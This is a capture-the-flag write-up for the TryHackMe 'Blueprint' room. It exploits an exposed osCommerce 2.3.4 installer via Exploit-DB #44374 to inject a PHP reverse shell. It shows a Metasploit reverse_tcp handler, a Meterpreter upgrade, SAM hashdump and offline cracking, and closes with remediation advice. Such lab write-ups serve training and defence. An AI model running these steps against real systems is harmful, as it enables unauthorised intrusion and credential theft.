# TryHackMe — Blueprint

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Windows 7
**NetBIOS Name:** `BLUEPRINT`
**Skills:** Web application fingerprinting, osCommerce 2.3.4.1 unauthenticated RCE (install-step configuration injection), Metasploit session upgrading, SAM hash dumping

> This writeup redacts flag values, keeping the method visible without handing over the room's answers directly.

## Summary

Blueprint is an easy-rated Windows 7 room built around an exposed osCommerce 2.3.4 e-commerce installation. The osCommerce installer directory was left in place and exposed, allowing a well-known unauthenticated remote code execution exploit that abuses the installer's configuration-writing step to inject arbitrary PHP (and from there, a reverse shell) directly into the application's config file. The resulting shell runs with SYSTEM privileges immediately — no separate privilege escalation step is required — and local account hashes are dumped for completeness.

## Enumeration

### Nmap

A broad set of Windows-typical ports was found:

```
80/tcp    open  http
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
443/tcp   open  ssl/http
445/tcp   open  microsoft-ds
3306/tcp  open  mysql
8080/tcp  open  http
49152-49160/tcp open  msrpc
```

Ports 80 and 443 returned nothing of interest. Port **8080**, however, hosted an **osCommerce 2.3.4** storefront/installation.

## Initial Access

### osCommerce 2.3.4 Unauthenticated RCE

Searching for known vulnerabilities:

```bash
searchsploit oscommerce 2.3.4
```

Several results were returned, including SQL injection and file upload issues, but the most direct path was a **remote code execution** exploit (Exploit-DB #44374, by Simon Scannell), which targets osCommerce's installer. The underlying flaw: if the `/install/` directory is not removed after setup (a very common oversight, and the case here), the installer's final configuration-writing step (`install.php?step=4`) takes attacker-supplied database configuration values and writes them, **unsanitized**, directly into a PHP configuration file (`configure.php`) as PHP code — meaning a crafted `DB_DATABASE` (or similar) field value can break out of its intended string context and inject arbitrary PHP.

```bash
searchsploit -m 44374.py
```

### Weaponizing the Exploit

The downloaded exploit script's payload variable was edited to use a Windows-targeted PHP reverse shell instead of its default placeholder command:

```python
payload = '\');'
payload += '<Windows PHP reverse shell payload>'
payload += '/*'
```

A Metasploit multi/handler was started to catch the resulting shell:

```
msfconsole
use multi/handler
set payload windows/shell/reverse_tcp
set LHOST <attacker-ip>
set LPORT 4444
run
```

### Triggering the Payload

```bash
python exploit.py
```

The exploit script writes the malicious configuration via the install step, then prints the URL of the now-poisoned `configure.php` file for the attacker to visit (triggering the injected PHP, and thus the reverse shell, since it runs on every page load):

```
http://<target-ip>:8080/oscommerce-2.3.4/catalog/install/includes/configure.php
```

Visiting this URL in a browser (or via `curl`) triggered the injected reverse shell payload, returning a shell on the Metasploit handler. Confirming identity:

```
whoami
```

returned **`nt authority\system`** directly — osCommerce (running under XAMPP's bundled Apache in this configuration) was running with full SYSTEM privileges, so no separate privilege escalation step was needed on this room.

## Post-Exploitation

### Upgrading to Meterpreter

The basic shell session was backgrounded and upgraded to a full Meterpreter session using Metasploit's built-in shell-to-Meterpreter upgrade:

```
background
sessions -u 1
```

### Dumping Local Hashes

With a Meterpreter session running as SYSTEM, local account hashes were dumped directly:

```
hashdump
```

This returned NTLM hashes for the local accounts, including a `lab` user account. The `lab` user's NTLM hash was cracked offline to complete the room's verification step, and the final flag was retrieved from the Administrator's desktop.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Exposed osCommerce installer directory | The `/install/` directory was left in place after setup, re-exposing the installation workflow to any visitor | Always remove or lock down the installer directory after completing setup, as explicitly recommended in osCommerce's own documentation |
| Unauthenticated RCE via installer configuration injection | The installer wrote attacker-supplied form values directly into a PHP configuration file without sanitization | Patch/upgrade osCommerce to a fixed version; never trust unauthenticated input when generating executable configuration files |
| Web service running with SYSTEM privileges | The web server process had far more privilege than necessary for serving a website | Run web server processes under a dedicated, low-privilege service account — never as SYSTEM or a local administrator |
| Weak/crackable local account password | The `lab` account's NTLM hash was crackable offline | Enforce strong, unique local account passwords |

## Tools Used

- `nmap` — port/service scanning
- `searchsploit` — vulnerability research and exploit retrieval
- osCommerce 2.3.4.1 RCE exploit (Exploit-DB #44374, Simon Scannell) — unauthenticated remote code execution
- Metasploit (`multi/handler`, session upgrading) — payload handling and shell-to-Meterpreter upgrade
- Meterpreter `hashdump` — local SAM hash extraction
- Offline hash cracking tools — recovering the `lab` user's password
